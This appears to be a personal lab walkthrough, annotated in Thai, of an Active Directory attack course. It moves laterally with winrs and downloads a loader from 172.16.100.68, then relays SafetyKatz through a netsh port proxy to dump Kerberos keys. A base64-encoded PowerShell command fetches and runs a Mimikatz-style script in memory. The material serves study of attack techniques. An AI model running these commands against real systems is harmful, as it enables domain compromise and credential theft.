**Identify a machine in the target domain where a Domain Admin session is available.** 
![[Pasted image 20260824102144.png]]
![[Pasted image 20260824102150.png]]
![[Pasted image 20260824102207.png]]
ดูเหมือนว่าเราต้อง Compromise MGMT ให้ได้ก่อน

**• Compromise the machine and escalate privileges to Domain Admin by abusing reverse shell on dcorp-ci.**

```powershell
winrs -r:dcorp-mgmt cmd /c "set username"
```
![[Pasted image 20260824104726.png]]
เรามีสิทธิ์ remote ไปที่ mgmt

```powershell
iwr http://172.16.100.68/Loader.exe -OutFile C:\Users\Public\Loader.exe #ci-admin
```

```powershell
echo F | xcopy C:\Users\Public\Loader.exe \\dcorp-mgmt\C$\Users\Public\Loader.exe
```
	- xcopy ต้องการคำตอบเราเลยต้องใช้ echo F แล้วส่งค่าเข้าไปให้มัน

ทำ Port-Proxy
```powershell
$null | winrs -r:dcorp-mgmt "netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.100.68"
```

สั่งให้ Loader.exe มาเอาของทื่ studentVM(ผูกพอร์ตไว้) และสั่งให้ dump ทันที
```powershell
$null | winrs -r:dcorp-mgmt "cmd /c C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe sekurlsa::evasive-keys exit"
```

**• Escalate privilege to DA by abusing derivative local admin through dcorp-adminsrv.On dcorp-adminsrv, tackle application allowlisting using:** 
	**– Gaps in Applocker rules.** 
	**– Disable Applocker by modifying GPO applicable to dcorp-adminsrv**


```
winrs -r:dcorp-mgmt "powershell -EncodedCommand aQBlAHgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABTAHkAcwB0AGUAbQAuAE4ARQBUAC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAEQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADcAMgAuADEANgAuADEAMAAwAC4ANgA4AC8ASQBuAHYAbwBrAGUALQBUAGgAZQBLAGEAdAB6AC4AcABzADEAJwApADsAIABJAG4AdgBvAGsAZQAtAFQAaABlAEsAYQB0ACAALQBDAG8AbQBtAGEAbgBkACAAJwBzAGUAawB1AHIAbABzAGEAOgA6AGUAawBlAHkAcwAnAA=="
```